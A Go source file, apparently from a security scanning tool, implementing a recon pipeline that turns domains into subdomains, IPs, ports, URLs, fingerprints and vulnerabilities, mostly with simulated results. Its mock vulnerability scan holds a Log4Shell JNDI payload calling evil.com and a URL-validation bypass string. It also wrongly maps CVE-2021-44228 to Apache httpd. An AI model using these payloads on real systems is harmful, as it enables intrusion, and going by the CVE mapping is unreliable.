package pipeline

import (
	"fmt"
	"regexp"
	"strconv"
	"strings"
)

// DataType 数据类型枚举
type DataType string

const (
	DataTypeDomain      DataType = "domain"
	DataTypeSubdomain   DataType = "subdomain"
	DataTypeIP          DataType = "ip"
	DataTypePort        DataType = "port"
	DataTypeURL         DataType = "url"
	DataTypeFingerprint DataType = "fingerprint"
	DataTypeVuln        DataType = "vulnerability"
	DataTypeMixed       DataType = "mixed"
)

// PipelineData 管道数据结构
type PipelineData struct {
	Type     DataType                 `json:"type"`
	Data     []map[string]interface{} `json:"data"`
	Metadata map[string]interface{}   `json:"metadata"`
}

// DataConverter 数据转换器
type DataConverter struct {
	converters map[string]func(input *PipelineData, outputType DataType) (*PipelineData, error)
}

// NewDataConverter 创建数据转换器
func NewDataConverter() *DataConverter {
	dc := &DataConverter{
		converters: make(map[string]func(input *PipelineData, outputType DataType) (*PipelineData, error)),
	}

	// 注册默认转换器
	dc.registerDefaultConverters()
	return dc
}

// registerDefaultConverters 注册默认转换器
func (dc *DataConverter) registerDefaultConverters() {
	// 域名 -> 子域名
	dc.converters["domain->subdomain"] = dc.domainToSubdomain
	// 子域名 -> IP
	dc.converters["subdomain->ip"] = dc.subdomainToIP
	// IP -> 端口
	dc.converters["ip->port"] = dc.ipToPort
	// 端口 -> URL
	dc.converters["port->url"] = dc.portToURL
	// URL -> 指纹
	dc.converters["url->fingerprint"] = dc.urlToFingerprint
	// 指纹 -> 漏洞
	dc.converters["fingerprint->vulnerability"] = dc.fingerprintToVuln
}

// Convert 转换数据格式
func (dc *DataConverter) Convert(input *PipelineData, outputType DataType) (*PipelineData, error) {
	if input.Type == outputType {
		return input, nil // 类型相同，无需转换
	}

	converterKey := fmt.Sprintf("%s->%s", input.Type, outputType)
	converter, exists := dc.converters[converterKey]
	if !exists {
		return nil, fmt.Errorf("不支持从 %s 到 %s 的数据转换", input.Type, outputType)
	}

	return converter(input, outputType)
}

// domainToSubdomain 域名转子域名
func (dc *DataConverter) domainToSubdomain(input *PipelineData, outputType DataType) (*PipelineData, error) {
	result := &PipelineData{
		Type:     DataTypeSubdomain,
		Data:     make([]map[string]interface{}, 0),
		Metadata: map[string]interface{}{"source": "domain_expansion"},
	}

	for _, item := range input.Data {
		domain, ok := item["domain"].(string)
		if !ok {
			continue
		}

		// 将域名作为根子域名添加
		result.Data = append(result.Data, map[string]interface{}{
			"subdomain": domain,
			"domain":    domain,
			"source":    "root_domain",
			"status":    "active",
		})
	}

	return result, nil
}

// subdomainToIP 子域名转IP
func (dc *DataConverter) subdomainToIP(input *PipelineData, outputType DataType) (*PipelineData, error) {
	result := &PipelineData{
		Type:     DataTypeIP,
		Data:     make([]map[string]interface{}, 0),
		Metadata: map[string]interface{}{"source": "dns_resolution"},
	}

	for _, item := range input.Data {
		subdomain, ok := item["subdomain"].(string)
		if !ok {
			continue
		}

		// 这里应该调用DNS解析，暂时使用模拟数据
		ip := dc.simulateDNSResolution(subdomain)
		if ip != "" {
			result.Data = append(result.Data, map[string]interface{}{
				"ip":        ip,
				"domain":    subdomain,
				"source":    "dns_resolution",
				"timestamp": "2025-08-09T17:30:00Z",
			})
		}
	}

	return result, nil
}

// ipToPort IP转端口
func (dc *DataConverter) ipToPort(input *PipelineData, outputType DataType) (*PipelineData, error) {
	result := &PipelineData{
		Type:     DataTypePort,
		Data:     make([]map[string]interface{}, 0),
		Metadata: map[string]interface{}{"source": "port_scan"},
	}

	commonPorts := []int{80, 443, 22, 21, 25, 53, 3389, 8080, 8443}

	for _, item := range input.Data {
		ip, ok := item["ip"].(string)
		if !ok {
			continue
		}

		// 模拟端口扫描结果
		for _, port := range commonPorts {
			if dc.simulatePortScan(ip, port) {
				result.Data = append(result.Data, map[string]interface{}{
					"ip":      ip,
					"port":    port,
					"status":  "open",
					"service": dc.getServiceName(port),
					"banner":  dc.getServiceBanner(port),
				})
			}
		}
	}

	return result, nil
}

// portToURL 端口转URL
func (dc *DataConverter) portToURL(input *PipelineData, outputType DataType) (*PipelineData, error) {
	result := &PipelineData{
		Type:     DataTypeURL,
		Data:     make([]map[string]interface{}, 0),
		Metadata: map[string]interface{}{"source": "url_construction"},
	}

	for _, item := range input.Data {
		ip, okIP := item["ip"].(string)
		port, okPort := item["port"]
		if !okIP || !okPort {
			continue
		}

		portNum := 0
		switch v := port.(type) {
		case int:
			portNum = v
		case float64:
			portNum = int(v)
		case string:
			portNum, _ = strconv.Atoi(strings.TrimSpace(v))
		}
		if !pipelinePortLooksWeb(portNum) {
			continue
		}

		// 根据端口构造URL
		scheme := "http"
		if pipelinePortPrefersHTTPS(portNum) {
			scheme = "https"
		}

		url := fmt.Sprintf("%s://%s:%d", scheme, ip, portNum)
		result.Data = append(result.Data, map[string]interface{}{
			"url":    url,
			"ip":     ip,
			"port":   portNum,
			"scheme": scheme,
		})
	}

	return result, nil
}

func pipelinePortLooksWeb(port int) bool {
	switch port {
	case 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90,
		443, 444, 800, 801, 808, 880, 888, 2080, 2375, 2376, 2379,
		3000, 3128, 4443, 4848, 5000, 5001, 5601, 5984, 5985, 5986,
		6443, 7001, 7002, 7443, 7474, 8000, 8001, 8002, 8003, 8008,
		8010, 8080, 8081, 8082, 8083, 8084, 8085, 8086, 8087, 8088,
		8089, 8090, 8161, 8181, 8443, 8444, 8500, 8800, 8843, 8880,
		8888, 8983, 9000, 9001, 9002, 9003, 9080, 9090, 9200, 9443,
		9444, 10000, 10250, 10255, 10443, 12443, 15671, 15672, 15692,
		50070, 50075:
		return true
	default:
		return false
	}
}

func pipelinePortPrefersHTTPS(port int) bool {
	switch port {
	case 443, 444, 4443, 5986, 6443, 7443, 8443, 8444, 8843, 9443, 9444, 10443, 12443, 15671:
		return true
	default:
		return false
	}
}

// urlToFingerprint URL转指纹
func (dc *DataConverter) urlToFingerprint(input *PipelineData, outputType DataType) (*PipelineData, error) {
	result := &PipelineData{
		Type:     DataTypeFingerprint,
		Data:     make([]map[string]interface{}, 0),
		Metadata: map[string]interface{}{"source": "fingerprint_scan"},
	}

	for _, item := range input.Data {
		url, ok := item["url"].(string)
		if !ok {
			continue
		}

		// 模拟指纹识别结果
		fingerprints := dc.simulateFingerprinting(url)
		for _, fp := range fingerprints {
			result.Data = append(result.Data, map[string]interface{}{
				"url":        url,
				"technology": fp["technology"],
				"version":    fp["version"],
				"category":   fp["category"],
				"confidence": fp["confidence"],
			})
		}
	}

	return result, nil
}

// fingerprintToVuln 指纹转漏洞
func (dc *DataConverter) fingerprintToVuln(input *PipelineData, outputType DataType) (*PipelineData, error) {
	result := &PipelineData{
		Type:     DataTypeVuln,
		Data:     make([]map[string]interface{}, 0),
		Metadata: map[string]interface{}{"source": "vulnerability_scan"},
	}

	for _, item := range input.Data {
		technology, okTech := item["technology"].(string)
		version, okVer := item["version"].(string)
		url, okURL := item["url"].(string)

		if !okTech || !okVer || !okURL {
			continue
		}

		// 模拟漏洞扫描结果
		vulns := dc.simulateVulnScan(technology, version)
		for _, vuln := range vulns {
			result.Data = append(result.Data, map[string]interface{}{
				"url":         url,
				"technology":  technology,
				"version":     version,
				"cve":         vuln["cve"],
				"severity":    vuln["severity"],
				"description": vuln["description"],
				"poc":         vuln["poc"],
			})
		}
	}

	return result, nil
}

// 辅助函数：模拟DNS解析
func (dc *DataConverter) simulateDNSResolution(domain string) string {
	// 简单的域名到IP映射模拟
	hash := 0
	for _, c := range domain {
		hash += int(c)
	}
	return fmt.Sprintf("192.168.1.%d", (hash%254)+1)
}

// 辅助函数：模拟端口扫描
func (dc *DataConverter) simulatePortScan(ip string, port int) bool {
	// 简单的模拟逻辑：常见端口有较高概率开放
	commonPorts := map[int]float64{80: 0.8, 443: 0.7, 22: 0.6, 8080: 0.5}
	probability, exists := commonPorts[port]
	if !exists {
		probability = 0.2
	}

	// 基于IP和端口的简单哈希来决定是否开放
	hash := 0
	for _, c := range ip {
		hash += int(c)
	}
	hash += port

	return float64(hash%100)/100.0 < probability
}

// 辅助函数：获取服务名称
func (dc *DataConverter) getServiceName(port int) string {
	services := map[int]string{
		80:   "http",
		443:  "https",
		22:   "ssh",
		21:   "ftp",
		25:   "smtp",
		53:   "dns",
		3389: "rdp",
		8080: "http-alt",
		8443: "https-alt",
	}

	if service, exists := services[port]; exists {
		return service
	}
	return "unknown"
}

// 辅助函数：获取服务横幅
func (dc *DataConverter) getServiceBanner(port int) string {
	banners := map[int]string{
		80:   "Apache/2.4.41 (Ubuntu)",
		443:  "nginx/1.18.0",
		22:   "OpenSSH_8.2p1 Ubuntu-4ubuntu0.5",
		21:   "vsftpd 3.0.3",
		25:   "Postfix smtpd",
		8080: "Apache Tomcat/9.0.65",
	}

	if banner, exists := banners[port]; exists {
		return banner
	}
	return ""
}

// 辅助函数：模拟指纹识别
func (dc *DataConverter) simulateFingerprinting(url string) []map[string]interface{} {
	fingerprints := []map[string]interface{}{
		{
			"technology": "Apache",
			"version":    "2.4.41",
			"category":   "Web Server",
			"confidence": 0.95,
		},
		{
			"technology": "PHP",
			"version":    "7.4.3",
			"category":   "Programming Language",
			"confidence": 0.85,
		},
	}

	// 根据URL特征添加不同的指纹
	if strings.Contains(url, ":8080") {
		fingerprints = append(fingerprints, map[string]interface{}{
			"technology": "Apache Tomcat",
			"version":    "9.0.65",
			"category":   "Application Server",
			"confidence": 0.90,
		})
	}

	return fingerprints
}

// 辅助函数：模拟漏洞扫描
func (dc *DataConverter) simulateVulnScan(technology, version string) []map[string]interface{} {
	vulns := []map[string]interface{}{}

	// 根据技术栈和版本模拟漏洞
	if technology == "Apache" && strings.HasPrefix(version, "2.4") {
		vulns = append(vulns, map[string]interface{}{
			"cve":         "CVE-2021-44228",
			"severity":    "Critical",
			"description": "Apache Log4j2 Remote Code Execution",
			"poc":         "${jndi:ldap://evil.com/a}",
		})
	}

	if technology == "PHP" {
		vulns = append(vulns, map[string]interface{}{
			"cve":         "CVE-2021-21702",
			"severity":    "High",
			"description": "PHP URL validation bypass",
			"poc":         "?url=http://evil.com@good.com/",
		})
	}

	return vulns
}

// ExtractDataFromOutput 从工具输出中提取数据
func (dc *DataConverter) ExtractDataFromOutput(output string, outputType DataType, regex string) (*PipelineData, error) {
	result := &PipelineData{
		Type:     outputType,
		Data:     make([]map[string]interface{}, 0),
		Metadata: map[string]interface{}{"source": "tool_output"},
	}

	if regex == "" {
		// 如果没有正则表达式，尝试按行分割并根据类型解析
		lines := strings.Split(strings.TrimSpace(output), "\n")
		for _, line := range lines {
			line = strings.TrimSpace(line)
			if line == "" {
				continue
			}

			data := dc.parseLineByType(line, outputType)
			if data != nil {
				result.Data = append(result.Data, data)
			}
		}
	} else {
		// 使用正则表达式提取数据
		re, err := regexp.Compile(regex)
		if err != nil {
			return nil, fmt.Errorf("无效的正则表达式: %v", err)
		}

		matches := re.FindAllStringSubmatch(output, -1)
		for _, match := range matches {
			if len(match) > 1 {
				data := dc.parseMatchByType(match, outputType)
				if data != nil {
					result.Data = append(result.Data, data)
				}
			}
		}
	}

	return result, nil
}

// parseLineByType 根据类型解析行数据
func (dc *DataConverter) parseLineByType(line string, dataType DataType) map[string]interface{} {
	switch dataType {
	case DataTypeDomain:
		if dc.isDomain(line) {
			return map[string]interface{}{"domain": line}
		}
	case DataTypeSubdomain:
		if dc.isDomain(line) {
			return map[string]interface{}{"subdomain": line}
		}
	case DataTypeIP:
		if dc.isIP(line) {
			return map[string]interface{}{"ip": line}
		}
	case DataTypeURL:
		if dc.isURL(line) {
			return map[string]interface{}{"url": line}
		}
	}
	return nil
}

// parseMatchByType 根据类型解析正则匹配结果
func (dc *DataConverter) parseMatchByType(match []string, dataType DataType) map[string]interface{} {
	if len(match) < 2 {
		return nil
	}

	switch dataType {
	case DataTypeDomain:
		return map[string]interface{}{"domain": match[1]}
	case DataTypeSubdomain:
		return map[string]interface{}{"subdomain": match[1]}
	case DataTypeIP:
		return map[string]interface{}{"ip": match[1]}
	case DataTypeURL:
		return map[string]interface{}{"url": match[1]}
	case DataTypePort:
		if len(match) >= 3 {
			return map[string]interface{}{
				"ip":   match[1],
				"port": match[2],
			}
		}
	}
	return nil
}

// 辅助验证函数
func (dc *DataConverter) isDomain(s string) bool {
	domainRegex := regexp.MustCompile(`^[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?(\.[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?)*\.[a-zA-Z]{2,}$`)
	return domainRegex.MatchString(s)
}

func (dc *DataConverter) isIP(s string) bool {
	ipRegex := regexp.MustCompile(`^(\d{1,3}\.){3}\d{1,3}$`)
	return ipRegex.MatchString(s)
}

func (dc *DataConverter) isURL(s string) bool {
	urlRegex := regexp.MustCompile(`^https?://`)
	return urlRegex.MatchString(s)
}
